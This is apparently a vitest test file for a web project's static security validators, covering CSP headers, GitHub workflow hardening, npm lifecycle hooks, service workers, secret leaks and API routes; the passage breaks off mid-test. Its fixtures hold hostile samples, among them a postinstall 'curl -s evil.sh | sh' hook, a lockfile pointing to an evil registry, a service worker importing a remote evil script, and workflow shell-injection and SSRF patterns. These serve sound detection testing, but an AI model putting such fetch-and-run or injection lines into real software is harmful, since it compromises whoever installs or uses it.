import fs from 'fs';
import os from 'os';
import path from 'path';
import { describe, it, expect } from 'vitest';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);
const sastValidators = require('./sast-validators.js');
const verifyBuild = require('../verify-build.js');
const approvalGate = require('../approval-gate.js');

const ROOT_DIR = path.resolve(__dirname, '../..');

describe('sast-validators (Adversarial & Live Security Verification)', () => {
  describe('validateNextConfigSecurityHeadersAst', () => {
    it('passes the repository next.config.ts without header or CSP violations', () => {
      const nextConfigCode = fs.readFileSync(path.join(ROOT_DIR, 'next.config.ts'), 'utf-8');
      expect(sastValidators.validateNextConfigSecurityHeadersAst(nextConfigCode)).toEqual([]);
    });

    it('flags SAMEORIGIN clickjacking regression, ungated unsafe-eval, production script-src unsafe-inline, missing worker-src/object-src, missing (!isDev) HSTS guard, and syntax errors', () => {
      const badNextConfig = `
        const nextConfig = {
          async headers() {
            const isDev = process.env.NODE_ENV !== 'production';
            const cspHeader = \`
              default-src 'self';
              script-src 'self' 'unsafe-eval' 'unsafe-inline';
              frame-ancestors 'none';
              form-action 'self';
              base-uri 'self';
            \`;
            return [{
              source: '/(.*)',
              headers: [
                { key: 'Content-Security-Policy', value: cspHeader },
                { key: 'Strict-Transport-Security', value: 'max-age=100' },
                { key: 'X-Content-Type-Options', value: 'text/plain' },
                { key: 'X-Frame-Options', value: 'SAMEORIGIN' },
                { key: 'Referrer-Policy', value: 'no-referrer' },
                { key: 'Permissions-Policy', value: 'camera=()' },
                { key: 'Cross-Origin-Opener-Policy', value: 'unsafe-none' },
              ],
            }];
          },
        };
        export default nextConfig;
      `;
      const violations = sastValidators.validateNextConfigSecurityHeadersAst(badNextConfig);
      expect(violations.some((v: string) => v.includes('X-Frame-Options must be "DENY"'))).toBe(true);
      expect(violations.some((v: string) => v.includes('X-Content-Type-Options must be "nosniff"'))).toBe(true);
      expect(violations.some((v: string) => v.includes('Cross-Origin-Opener-Policy must be "same-origin"'))).toBe(true);
      expect(violations.some((v: string) => v.includes('Strict-Transport-Security must enforce max-age=63072000'))).toBe(true);
      expect(violations.some((v: string) => v.includes("object-src 'none'"))).toBe(true);
      expect(violations.some((v: string) => v.includes("worker-src 'self' blob:"))).toBe(true);
      expect(violations.some((v: string) => v.includes("CSP 'unsafe-eval' must be strictly gated"))).toBe(true);
      expect(violations.some((v: string) => v.includes("script-src must not contain 'unsafe-inline'"))).toBe(true);

      const parseErr = sastValidators.validateNextConfigSecurityHeadersAst('const broken = {{{');
      expect(parseErr[0]).toContain('Failed to parse next.config.ts AST');

      const missingMethod = sastValidators.validateNextConfigSecurityHeadersAst('export default {};');
      expect(missingMethod[0]).toContain('must export async headers()');

      const misplacedPublicIsr = `
        const nextConfig = {
          async headers() {
            const publicIsrCspHeader = "default-src 'self'; script-src 'self' 'unsafe-inline'; object-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'";
            const publicIsrPrefixes = ['/genres', '/account'];
            return publicIsrPrefixes.map((source) => ({
              source,
              headers: [
                { key: 'Content-Security-Policy', value: publicIsrCspHeader },
                { key: 'X-Frame-Options', value: 'DENY' },
                { key: 'X-Content-Type-Options', value: 'nosniff' },
                { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
                { key: 'Permissions-Policy', value: 'camera=()' },
                { key: 'Cross-Origin-Opener-Policy', value: 'same-origin' },
                { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains' },
              ],
            }));
          },
        };
        export default nextConfig;
      `;
      const isrViolations = sastValidators.validateNextConfigSecurityHeadersAst(misplacedPublicIsr);
      expect(
        isrViolations.some((v: string) => v.includes('only target explicit zero-auth (public) discovery hub prefixes'))
      ).toBe(true);

      const directAccountIsr = `
        const nextConfig = {
          async headers() {
            const publicIsrCspHeader = "default-src 'self'; script-src 'self' 'unsafe-inline'; object-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'";
            return [{
              source: '/(.*)',
              headers: [
                { key: 'Content-Security-Policy', value: publicIsrCspHeader },
              ],
            }];
          },
        };
        export default nextConfig;
      `;
      const rootIsrViolations = sastValidators.validateNextConfigSecurityHeadersAst(directAccountIsr);
      expect(rootIsrViolations.length).toBeGreaterThan(0);
    });
  });

  describe('validateNextBuildHeaderManifest', () => {
    it('accepts valid compiled production routes-manifest headers and flags tampered manifests', () => {
      const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'bookarium-manifest-'));
      try {
        const missingPath = path.join(tmpDir, 'missing.json');
        expect(sastValidators.validateNextBuildHeaderManifest(missingPath, tmpDir)[0]).toContain(
          'Missing compiled Next.js routes manifest'
        );

        const invalidJsonPath = path.join(tmpDir, 'invalid.json');
        fs.writeFileSync(invalidJsonPath, '{bad json', 'utf-8');
        expect(sastValidators.validateNextBuildHeaderManifest(invalidJsonPath, tmpDir)[0]).toContain(
          'Failed to parse'
        );

        const validManifestPath = path.join(tmpDir, 'valid-routes.json');
        fs.writeFileSync(
          validManifestPath,
          JSON.stringify({
            headers: [
              {
                source: '/(.*)',
                headers: [
                  { key: 'X-Frame-Options', value: 'DENY' },
                  { key: 'X-Content-Type-Options', value: 'nosniff' },
                  { key: 'Cross-Origin-Opener-Policy', value: 'same-origin' },
                  { key: 'Strict-Transport-Security', value: 'max-age=63072000; includeSubDomains' },
                  {
                    key: 'Content-Security-Policy',
                    value:
                      "default-src 'self'; script-src 'self' https://challenges.cloudflare.com; style-src 'self' 'unsafe-inline'; worker-src 'self' blob:; object-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'",
                  },
                ],
              },
            ],
          }),
          'utf-8'
        );
        expect(sastValidators.validateNextBuildHeaderManifest(validManifestPath, tmpDir)).toEqual([]);

        const unsafeManifestPath = path.join(tmpDir, 'unsafe-routes.json');
        fs.writeFileSync(
          unsafeManifestPath,
          JSON.stringify({
            headers: [
              {
                source: '/(.*)',
                headers: [
                  { key: 'X-Frame-Options', value: 'SAMEORIGIN' },
                  { key: 'X-Content-Type-Options', value: 'wrong' },
                  { key: 'Cross-Origin-Opener-Policy', value: 'same-origin-allow-popups' },
                  { key: 'Strict-Transport-Security', value: 'max-age=0' },
                  {
                    key: 'Content-Security-Policy',
                    value: "default-src 'self'; script-src 'unsafe-eval' 'unsafe-inline'",
                  },
                  { key: 'X-Powered-By', value: 'Next.js' },
                ],
              },
            ],
          }),
          'utf-8'
        );
        const unsafeViolations = sastValidators.validateNextBuildHeaderManifest(unsafeManifestPath, tmpDir);
        expect(unsafeViolations.length).toBe(9);
        expect(unsafeViolations.some((v: string) => v.includes('X-Powered-By'))).toBe(true);
        expect(unsafeViolations.some((v: string) => v.includes("must not contain 'unsafe-eval'"))).toBe(true);
        expect(unsafeViolations.some((v: string) => v.includes("script-src must not contain 'unsafe-inline'"))).toBe(true);
        expect(unsafeViolations.some((v: string) => v.includes("worker-src 'self' blob:"))).toBe(true);
      } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
      }
    });
  });

  describe('validateGitHubWorkflowSecurity', () => {
    it('passes all repository .github/workflows/*.yml files cleanly', () => {
      const violations = sastValidators.validateGitHubWorkflowSecurity(
        path.join(ROOT_DIR, '.github', 'workflows'),
        ROOT_DIR
      );
      expect(violations).toEqual([]);
    });

    it('catches missing permissions, pull_request_target write escalation, mutable @v4 uses:, and shell context injections', () => {
      const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'bookarium-wf-'));
      try {
        const insecureYml = path.join(tmpDir, 'unsafe.yml');
        fs.writeFileSync(
          insecureYml,
          `name: Unsafe Workflow
on:
  pull_request_target:
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: ./local-action
      - run: echo "\${{ github.event.inputs.tag }}"
      - run: |
          echo "Head ref: \${{ github.head_ref }}"
          echo "Safe line"
      - run: |-
          echo "Chomped input: \${{ inputs.tag }}"
      - run: echo "finished"
contents: write
`,
          'utf-8'
        );

        const violations = sastValidators.validateGitHubWorkflowSecurity(tmpDir, tmpDir);
        expect(violations.some((v: string) => v.includes('Missing explicit top-level "permissions:"'))).toBe(true);
        expect(violations.some((v: string) => v.includes('Combining "pull_request_target" with write permissions'))).toBe(true);
        expect(violations.some((v: string) => v.includes('Unpinned mutable GitHub Action reference "actions/checkout@v4"'))).toBe(true);
        expect(violations.some((v: string) => v.includes('persist-credentials: false'))).toBe(true);
        expect(violations.some((v: string) => v.includes('./local-action'))).toBe(false);
        expect(violations.some((v: string) => v.includes('inside "run:" command'))).toBe(true);
        expect(violations.some((v: string) => v.includes('inside "run:" script block'))).toBe(true);
        expect(violations.filter((v: string) => v.includes('inside "run:" script block')).length).toBeGreaterThanOrEqual(2);
      } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
      }
    });

    it('rejects zero-checkout workflows calling context-dependent gh CLI commands without GH_REPO or --repo', () => {
      const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'bookarium-wf-gh-'));
      try {
        const missingRepoWf = path.join(tmpDir, 'no-checkout-missing-repo.yml');
        fs.writeFileSync(
          missingRepoWf,
          `name: Zero Checkout Missing Repo
on:
  push:
    branches: [master]
permissions:
  contents: read
jobs:
  tag:
    permissions:
      contents: write
    runs-on: ubuntu-latest
    steps:
      - run: gh release view catalog-cache
`,
          'utf-8'
        );

        const safeZeroCheckoutWf = path.join(tmpDir, 'no-checkout-safe.yml');
        fs.writeFileSync(
          safeZeroCheckoutWf,
          `name: Zero Checkout Safe Repo
on:
  push:
    branches: [master]
permissions:
  contents: read
jobs:
  tag:
    permissions:
      contents: write
    runs-on: ubuntu-latest
    steps:
      - env:
          GH_REPO: \${{ github.repository }}
        run: gh release view catalog-cache --repo "\${GITHUB_REPOSITORY}"
`,
          'utf-8'
        );

        const violations = sastValidators.validateGitHubWorkflowSecurity(tmpDir, tmpDir);
        expect(violations).toEqual([
          expect.stringContaining('no-checkout-missing-repo.yml: Zero-checkout workflow runs "gh release" without "GH_REPO:" or "--repo"/"-R"'),
        ]);
      } finally {
        fs.rmSync(tmpDir, { recursive: true, force: true });
      }
    });

    it('detects per-job zero-checkout gh gaps, bare always(), catalog-sync master/checksum regressions, release verify write-job scopes, and missing dependabot cooldown', () => {
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'bookarium-wf-adv-'));
      const wfDir = path.join(tmpRoot, 'workflows');
      fs.mkdirSync(wfDir, { recursive: true });
      try {
        fs.writeFileSync(
          path.join(tmpRoot, 'dependabot.yml'),
          `version: 2
updates:
  - package-ecosystem: "npm"
    directory: "/"
`,
          'utf-8'
        );

        fs.writeFileSync(
          path.join(wfDir, 'catalog-sync.yml'),
          `name: Catalog Sync
on: workflow_dispatch
permissions:
  contents: read
jobs:
  sync:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@34e114876b0b41c39075579d7c02ef8e9f839422
        with:
          persist-credentials: false
      - run: node scripts/sync-gutenberg-catalog.js --reconcile-formats=r2.json
  publish-cache:
    if: always()
    runs-on: ubuntu-latest
    steps:
      - run: gh release upload catalog-cache file.gz
`,
          'utf-8'
        );

        fs.writeFileSync(
          path.join(wfDir, 'release.yml'),
          `name: Release
on: workflow_dispatch
permissions:
  contents: write
jobs:
  verify:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@34e114876b0b41c39075579d7c02ef8e9f839422
        with:
          persist-credentials: false
      - run: npm run verify
`,
          'utf-8'
        );

        const violations = sastValidators.validateGitHubWorkflowSecurity(wfDir, tmpRoot);
        expect(violations.some((v: string) => v.includes('job "publish-cache"') && v.includes('--repo"/"-R"'))).toBe(true);
        expect(violations.some((v: string) => v.includes('Bare "always()"'))).toBe(true);
        expect(violations.some((v: string) => v.includes('must enforce --require-checksum'))).toBe(true);
        expect(violations.some((v: string) => v.includes('restrict catalog-cache updates strictly to refs/heads/master'))).toBe(true);
        expect(violations.some((v: string) => v.includes('Top-level permissions must remain read-only'))).toBe(true);
        expect(violations.some((v: string) => v.includes('must not execute with contents: write permissions'))).toBe(true);
        expect(violations.some((v: string) => v.includes('dependabot.yml') && v.includes('cooldown.default-days'))).toBe(true);
      } finally {
        fs.rmSync(tmpRoot, { recursive: true, force: true });
      }
    });

    it('accepts live repository .github/workflows/release.yml with workflow_run env bindings and job isolation', () => {
      const wfDir = path.join(ROOT_DIR, '.github', 'workflows');
      const violations = sastValidators.validateGitHubWorkflowSecurity(wfDir, ROOT_DIR);
      expect(violations.filter((v: string) => v.includes('release.yml'))).toEqual([]);
    });

    it('Batch B (SEC-9): flags workflow_run head_sha checkouts lacking head_repository.full_name == github.repository', () => {
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'bookarium-wf-run-repo-'));
      try {
        const wfDir = path.join(tmpRoot, '.github', 'workflows');
        fs.mkdirSync(wfDir, { recursive: true });
        fs.writeFileSync(
          path.join(wfDir, 'release.yml'),
          `name: Release
on:
  workflow_run:
    workflows: ['CI']
    types: [completed]
permissions:
  contents: read
jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: \${{ github.event.workflow_run.head_sha }}
          persist-credentials: false
`,
          'utf-8'
        );
        const badViolations = sastValidators.validateGitHubWorkflowSecurity(wfDir, tmpRoot);
        expect(
          badViolations.some((v: string) =>
            v.includes('head_repository.full_name == github.repository')
          )
        ).toBe(true);

        fs.writeFileSync(
          path.join(wfDir, 'release.yml'),
          `name: Release
on:
  workflow_run:
    workflows: ['CI']
    types: [completed]
permissions:
  contents: read
jobs:
  check:
    if: github.event.workflow_run.head_repository.full_name == github.repository
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
        with:
          ref: \${{ github.event.workflow_run.head_sha }}
          persist-credentials: false
`,
          'utf-8'
        );
        const okViolations = sastValidators.validateGitHubWorkflowSecurity(wfDir, tmpRoot);
        expect(okViolations).toEqual([]);
      } finally {
        fs.rmSync(tmpRoot, { recursive: true, force: true });
      }
    });

    it('Batch A (SEC-H2): flags workflow_dispatch jobs referencing privileged secrets without refs/heads/master if:', () => {
      const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'bookarium-wf-dispatch-master-'));
      try {
        const wfDir = path.join(tmpRoot, '.github', 'workflows');
        fs.mkdirSync(wfDir, { recursive: true });
        fs.writeFileSync(
          path.join(wfDir, 'r2-sync.yml'),
          `name: R2 Sync
on:
  workflow_dispatch:
permissions:
  contents: read
jobs:
  sync:
    runs-on: ubuntu-latest
    steps:
      - env:
          R2_SECRET_ACCESS_KEY: \${{ secrets.R2_SECRET_ACCESS_KEY }}
        run: echo sync
`,
          'utf-8'
        );
        const badViolations = sastValidators.validateGitHubWorkflowSecurity(wfDir, tmpRoot);
        expect(
          badViolations.some((v: string) =>
            v.includes('workflow_dispatch job "sync"') && v.includes('refs/heads/master')
          )
        ).toBe(true);

        fs.writeFileSync(
          path.join(wfDir, 'r2-sync.yml'),
          `name: R2 Sync
on:
  workflow_dispatch:
permissions:
  contents: read
jobs:
  sync:
    if: github.ref == 'refs/heads/master'
    runs-on: ubuntu-latest
    steps:
      - env:
          R2_SECRET_ACCESS_KEY: \${{ secrets.R2_SECRET_ACCESS_KEY }}
        run: echo sync
`,
          'utf-8'
        );
        expect(sastValidators.validateGitHubWorkflowSecurity(wfDir, tmpRoot)).toEqual([]);
      } finally {
        fs.rmSync(tmpRoot, { recursive: true, force: true });
      }
    });
  });

  describe('validatePackageLockAndLifecycle', () => {
    it('validates real repo package.json / package-lock.json and rejects tampered lockfiles or lifecycle hooks', () => {
      const pkgData = JSON.parse(fs.readFileSync(path.join(ROOT_DIR, 'package.json'), 'utf-8'));
      const lockData = JSON.parse(fs.readFileSync(path.join(ROOT_DIR, 'package-lock.json'), 'utf-8'));
      expect(sastValidators.validatePackageLockAndLifecycle(lockData, pkgData)).toEqual([]);

      const badViolations = sastValidators.validatePackageLockAndLifecycle(
        {
          lockfileVersion: 2,
          packages: {
            '': { dependencies: { react: '^18.0.0' } },
            'node_modules/evil': {
              resolved: 'https://evil-registry.example/evil.tgz',
              integrity: 'sha1-weak',
            },
          },
        },
        {
          scripts: { postinstall: 'curl -s evil.sh | sh', prepare: 'evil' },
          dependencies: { react: '^19.0.0' },
        }
      );

      expect(badViolations.some((v: string) => v.includes('lockfileVersion must be >= 3'))).toBe(true);
      expect(badViolations.some((v: string) => v.includes('Unauthorized npm lifecycle script "postinstall"'))).toBe(true);
      expect(badViolations.some((v: string) => v.includes('Unexpected "prepare" script'))).toBe(true);
      expect(badViolations.some((v: string) => v.includes('out of sync with package-lock.json'))).toBe(true);
      expect(badViolations.some((v: string) => v.includes('untrusted or non-HTTPS registry'))).toBe(true);
      expect(badViolations.some((v: string) => v.includes('missing a valid SHA-512 SRI integrity digest'))).toBe(true);

      const copyleftViolations = sastValidators.validatePackageLockAndLifecycle(
        {
          lockfileVersion: 3,
          packages: {
            '': { dependencies: {} },
            'node_modules/sharp-lgpl': {
              license: 'LGPL-3.0-or-later',
              resolved: 'https://registry.npmjs.org/sharp-lgpl/-/sharp-lgpl-1.0.0.tgz',
              integrity: 'sha512-abc',
            },
            'node_modules/gpl-pkg': {
              license: 'GPL-3.0-only',
              resolved: 'https://registry.npmjs.org/gpl-pkg/-/gpl-pkg-1.0.0.tgz',
              integrity: 'sha512-def',
            },
            'node_modules/dual-agpl': {
              license: '(MIT OR AGPL-3.0-or-later)',
              resolved: 'https://registry.npmjs.org/dual-agpl/-/dual-agpl-1.0.0.tgz',
              integrity: 'sha512-ghi',
            },
            'node_modules/legacy-gpl': {
              licenses: [{ type: 'GPL-2.0' }],
              resolved: 'https://registry.npmjs.org/legacy-gpl/-/legacy-gpl-1.0.0.tgz',
              integrity: 'sha512-jkl',
            },
          },
        },
        { dependencies: {} }
      );
      expect(copyleftViolations.some((v: string) => v.includes('sharp-lgpl'))).toBe(false);
      expect(copyleftViolations.some((v: string) => v.includes('gpl-pkg') && v.includes('GPL-3.0-only'))).toBe(true);
      expect(copyleftViolations.some((v: string) => v.includes('dual-agpl') && v.includes('AGPL-3.0-or-later'))).toBe(true);
      expect(copyleftViolations.some((v: string) => v.includes('legacy-gpl') && v.includes('GPL-2.0'))).toBe(true);
    });
  });

  describe('validateServiceWorkerSecurity', () => {
    it('passes live public/sw.js and flags missing cross-origin, CACHE_URLS, auth, eval, or comment-spoofed guards', () => {
      const swCode = fs.readFileSync(path.join(ROOT_DIR, 'public', 'sw.js'), 'utf-8');
      expect(sastValidators.validateServiceWorkerSecurity(swCode)).toEqual([]);

      const badSw = `
        importScripts('https://cdn.example/evil.js');
        cache.put('/auth/callback', response);
      `;
      const violations = sastValidators.validateServiceWorkerSecurity(badSw);
      expect(violations).toHaveLength(5);

      const commentSpoofedSw = `
        // request.method !== 'GET'
        // url.origin !== self.location.origin
        // MAX_MESSAGE_PRECACHE_URLS parsed.origin !== self.location.origin
        // parsed.pathname.startsWith('/auth/') parsed.pathname.startsWith('/api/')
        self.addEventListener('fetch', (event) => {
          event.respondWith(fetch(event.request));
        });
      `;
      const spoofViolations: string[] = sastValidators.validateServiceWorkerSecurity(commentSpoofedSw);
      expect(spoofViolations.some((v) => v.includes('bypass non-GET requests'))).toBe(true);
      expect(spoofViolations.some((v) => v.includes('never cache /auth/callback'))).toBe(true);
      expect(spoofViolations.some((v) => v.includes('cross-origin pass-through'))).toBe(true);
      expect(spoofViolations.some((v) => v.includes('CACHE_URLS handler'))).toBe(true);

      const unsafeExtractSw = `
        function extractStaticAssetUrlsFromHtml(htmlText) {
          return htmlText.match(/\\/_next\\/static\\/[^"']+\\.js/g) || [];
        }
        self.addEventListener('fetch', (event) => {
          const url = new URL(event.request.url);
          if (event.request.method !== 'GET') return;
          if (url.origin !== self.location.origin) return;
          if (url.pathname.startsWith('/auth/')) return;
          event.respondWith(fetch(event.request));
        });
        self.addEventListener('message', (event) => {
          if (event.data && event.data.type === 'CACHE_URLS') {
            event.data.urls.slice(0, 50).forEach((raw) => {
              const parsed = new URL(raw, self.location.origin);
              if (parsed.origin !== self.location.origin) return;
              if (parsed.pathname.startsWith('/auth/') || parsed.pathname.startsWith('/api/')) return;
            });
          }
        });
      `;
      const extractViolations: string[] = sastValidators.validateServiceWorkerSecurity(unsafeExtractSw);
      expect(extractViolations.some((v) => v.includes('".." path traversal'))).toBe(true);

      const helperRefactoredSw = `
        const MAX_MESSAGE_PRECACHE_URLS = 50;
        const MAX_DYNAMIC_CACHE_ENTRIES = 50;
        function isSafePath(raw) {
          const parsed = new URL(raw, self.location.origin);
          if (parsed.origin !== self.location.origin) return null;
          if (
            parsed.pathname.startsWith('/auth/') ||
            parsed.pathname.startsWith('/api/') ||
            parsed.pathname.startsWith('/covers/') ||
            parsed.pathname.startsWith('/og/')
          ) {
            return null;
          }
          return parsed.pathname;
        }
        self.addEventListener('message', (e) => {
          if (e.data.type === 'CACHE_URLS') {
            e.data.urls.slice(0, MAX_MESSAGE_PRECACHE_URLS).map(isSafePath);
          }
        });
        self.addEventListener('fetch', (ev) => {
          const req = ev.request;
          if (req.method !== 'GET') return;
          const u = new URL(req.url);
          if (u.origin !== self.location.origin) return;
          if (u.pathname.startsWith('/auth/')) return;
          if (u.pathname.startsWith('/covers/') || u.pathname.startsWith('/og/')) return;
          if (MAX_DYNAMIC_CACHE_ENTRIES > 0) {
            cache.delete(req);
            ev.respondWith(fetch(req));
          }
        });
      `;
      expect(sastValidators.validateServiceWorkerSecurity(helperRefactoredSw)).toEqual([]);

      const missingCoverExclusionSw = helperRefactoredSw.replace("startsWith('/covers/')", "startsWith('/other/')");
      const coverViolations: string[] = sastValidators.validateServiceWorkerSecurity(missingCoverExclusionSw);
      expect(coverViolations.some((v) => v.includes('/covers/') && v.includes('/og/'))).toBe(true);

      const parseErr = sastValidators.validateServiceWorkerSecurity('self.addEventListener(');
      expect(parseErr.some((v: string) => v.includes('Failed to parse Service Worker'))).toBe(true);
    });
  });

  describe('validateEnvAndPrivilegeBoundariesAst', () => {
    it('passes live repository config/client files and detects bracket, destructured, aliased, and client privilege leaks', () => {
      const documentedEnvVars = new Set([
        'NEXT_PUBLIC_SITE_URL',
        'NEXT_PUBLIC_SUPABASE_URL',
        'NEXT_PUBLIC_SUPABASE_ANON_KEY',
        'SUPABASE_SERVICE_ROLE_KEY',
        'R2_ACCOUNT_ID',
        'R2_BUCKET_NAME',
        'R2_ACCESS_KEY_ID',
        'R2_SECRET_ACCESS_KEY',
      ]);
      const runtimePlatformEnvVars = new Set(['NODE_ENV', 'CI']);

      const useAuthCode = fs.readFileSync(path.join(ROOT_DIR, 'src/stores/useAuthStore.ts'), 'utf-8');
      expect(
        sastValidators.validateEnvAndPrivilegeBoundariesAst(useAuthCode, {
          filePath: 'src/stores/useAuthStore.ts',
          documentedEnvVars,
          runtimePlatformEnvVars,
        })
      ).toEqual([]);

      const r2ClientCode = fs.readFileSync(path.join(ROOT_DIR, 'src/lib/r2-client.ts'), 'utf-8');
      expect(
        sastValidators.validateEnvAndPrivilegeBoundariesAst(r2ClientCode, {
          filePath: 'src/lib/r2-client.ts',
          documentedEnvVars,
          runtimePlatformEnvVars,
        })
      ).toEqual([]);

      // CommonJS CLI scripts with top-level early `return;` must parse cleanly without false parse errors
      const qualityReportCode = fs.readFileSync(
        path.join(ROOT_DIR, 'scripts/generate-quality-report.js'),
        'utf-8'
      );
      expect(
        sastValidators.validateEnvAndPrivilegeBoundariesAst(qualityReportCode, {
          filePath: 'scripts/generate-quality-report.js',
          documentedEnvVars,
          runtimePlatformEnvVars,
        })
      ).toEqual([]);

      const clientCommentSafe = `
        'use client';
        /** Never expose SUPABASE_SERVICE_ROLE_KEY or process.env.SECRET_DUMMY here. */
        export const ok = process.env.NODE_ENV === 'production';
      `;
      expect(
        sastValidators.validateEnvAndPrivilegeBoundariesAst(clientCommentSafe, {
          filePath: 'src/app/page.tsx',
          documentedEnvVars,
          runtimePlatformEnvVars,
        })
      ).toEqual([]);

      const clientBypass = `
        'use client';
        const { NEXT_PUBLIC_API_SECRET, NEXT_PUBLIC_R2_ACCESS_KEY_ID, NEXT_PUBLIC_R2_ACCOUNT_ID } = process.env;
        const hiddenKey = process.env['UNDOCUMENTED_CLIENT_FLAG'];
        const roleKey = process.env['SUPABASE_' + 'SERVICE_ROLE_KEY'];
        const r2Secret = process.env['R2_' + 'SECRET_ACCESS_KEY'];
        const r2Access = process.env.R2_ACCESS_KEY_ID;
        export const debug = { NEXT_PUBLIC_API_SECRET, NEXT_PUBLIC_R2_ACCESS_KEY_ID, NEXT_PUBLIC_R2_ACCOUNT_ID, hiddenKey, roleKey, r2Secret, r2Access };
      `;
      const violations: Array<{ file: string; issue: string }> =
        sastValidators.validateEnvAndPrivilegeBoundariesAst(clientBypass, {
          filePath: 'src/app/custom/ClientPanel.tsx',
          documentedEnvVars,
          runtimePlatformEnvVars,
        });
      expect(violations.some((v) => v.issue.includes('NEXT_PUBLIC_API_SECRET') && v.issue.includes('prefixed with NEXT_PUBLIC_'))).toBe(true);
      expect(violations.some((v) => v.issue.includes('NEXT_PUBLIC_R2_ACCESS_KEY_ID') && v.issue.includes('prefixed with NEXT_PUBLIC_'))).toBe(true);
      expect(violations.some((v) => v.issue.includes('NEXT_PUBLIC_R2_ACCOUNT_ID') && v.issue.includes('prefixed with NEXT_PUBLIC_'))).toBe(true);
      expect(violations.some((v) => v.issue.includes('Undocumented environment variable "UNDOCUMENTED_CLIENT_FLAG"'))).toBe(true);
      expect(violations.some((v) => v.issue.includes('Forbidden SUPABASE_SERVICE_ROLE_KEY reference'))).toBe(true);
      expect(violations.some((v) => v.issue.includes('Forbidden server-only secret "R2_SECRET_ACCESS_KEY" reference'))).toBe(true);
      expect(violations.some((v) => v.issue.includes('Forbidden server-only secret "R2_ACCESS_KEY_ID" reference'))).toBe(true);

      const aliasedCli = `
        export function run(env = process.env) {
          return env['UNDOCUMENTED_CLI_SECRET'] || env.SUPABASE_SERVICE_ROLE_KEY;
        }
      `;
      const cliViolations: Array<{ file: string; issue: string }> =
        sastValidators.validateEnvAndPrivilegeBoundariesAst(aliasedCli, {
          filePath: 'scripts/custom-cli.js',
          documentedEnvVars,
          runtimePlatformEnvVars,
        });
      expect(cliViolations).toEqual([
        {
          file: 'scripts/custom-cli.js',
          issue: 'Undocumented environment variable "UNDOCUMENTED_CLI_SECRET" (must be documented in .env.example).',
        },
      ]);

      const badAst = sastValidators.validateEnvAndPrivilegeBoundariesAst('const x = ;', {
        filePath: 'src/broken.ts',
      });
      expect(badAst.some((v: { issue: string }) => v.issue.includes('Failed to parse module AST'))).toBe(true);
    });
  });

  describe('validateApiRoutesSecurityAst', () => {
    it('passes all live src/app/api route handlers and catches missing limiter, tainted fetch, and manual-redirect omissions', () => {
      const apiFiles = [
        'src/app/api/books/route.ts',
        'src/app/api/books/translations/route.ts',
        'src/app/api/books/content/route.ts',
        'src/app/api/profiles/card/route.ts',
        'src/app/auth/callback/route.ts',
        'src/app/covers/[file]/route.ts',
        'src/app/og/books/[file]/route.ts',
      ];
      for (const relRoute of apiFiles) {
        const code = fs.readFileSync(path.join(ROOT_DIR, relRoute), 'utf-8');
        expect(sastValidators.validateApiRoutesSecurityAst(code, relRoute)).toEqual([]);
      }

      const mixedMethodRoute = `
        import { NextResponse } from 'next/server';
        import { booksApiRateLimiter } from '@/lib/rate-limiter';
        export async function GET() {
          booksApiRateLimiter.check('127.0.0.1');
          return NextResponse.json({ ok: true });
        }
        export async function POST() {
          return NextResponse.json({ ok: false });
        }
      `;
      const mixedViolations: Array<{ issue: string }> = sastValidators.validateApiRoutesSecurityAst(
        mixedMethodRoute,
        'src/app/api/mixed/route.ts'
      );
      expect(
        mixedViolations.some((v) => v.issue.includes('(POST)') && v.issue.includes('RateLimiter.check()'))
      ).toBe(true);

      const unsafeArrowRoute = `
        import { NextRequest, NextResponse } from 'next/server';
        export const POST = async (req: NextRequest) => {
          const urlParam = new URL(req.url).searchParams.get('target') || '';
          const res = await fetch(urlParam);
          return NextResponse.json({ ok: res.ok });
        };
      `;
      const arrowViolations: Array<{ issue: string }> = sastValidators.validateApiRoutesSecurityAst(
        unsafeArrowRoute,
        'src/app/api/custom/route.ts'
      );
      expect(arrowViolations.some((v) => v.issue.includes('Tainted user parameter passed to fetch()'))).toBe(true);
      expect(arrowViolations.some((v) => v.issue.includes('missing mandatory RateLimiter.check()'))).toBe(true);

      const brokenProxyRoute = `
        import { bookContentRateLimiter } from '@/lib/rate-limiter';
        import { isAllowedR2EndpointUrl } from '@/lib/r2-client';
        export async function GET(req: Request) {
          bookContentRateLimiter.check('127.0.0.1');
          const safe = isAllowedR2EndpointUrl('https://acct.r2.cloudflarestorage.com/b/k');
          if (!safe) return null;
          await fetch('https://aleph.gutenberg.org/1.txt', { redirect: 'manual' });
          return fetch('https://aleph.gutenberg.org/1-fallback.txt');
        }
      `;
      const proxyViolations: Array<{ issue: string }> = sastValidators.validateApiRoutesSecurityAst(
        brokenProxyRoute,
        'src/app/api/books/content/route.ts'
      );
      expect(proxyViolations.some((v) => v.issue.includes('redirect: "manual"'))).toBe(true);
      expect(
        proxyViolations.some((v) =>
          v.issue.includes('strictly from private Cloudflare R2 without runtime Project Gutenberg')
        )
      ).toBe(true);
    });
  });

  describe('validateRedirectRoutesAst', () => {
    it('passes live auth callback route and detects external HTTP redirects and unsanitized searchParams redirects', () => {
      const callbackPath = 'src/app/auth/callback/route.ts';
      const callbackCode = fs.readFileSync(path.join(ROOT_DIR, callbackPath), 'utf-8');
      expect(sastValidators.validateRedirectRoutesAst(callbackCode, callbackPath)).toEqual([]);

      const badRedirects = `
        import { NextResponse } from 'next/server';
        import { redirect } from 'next/navigation';
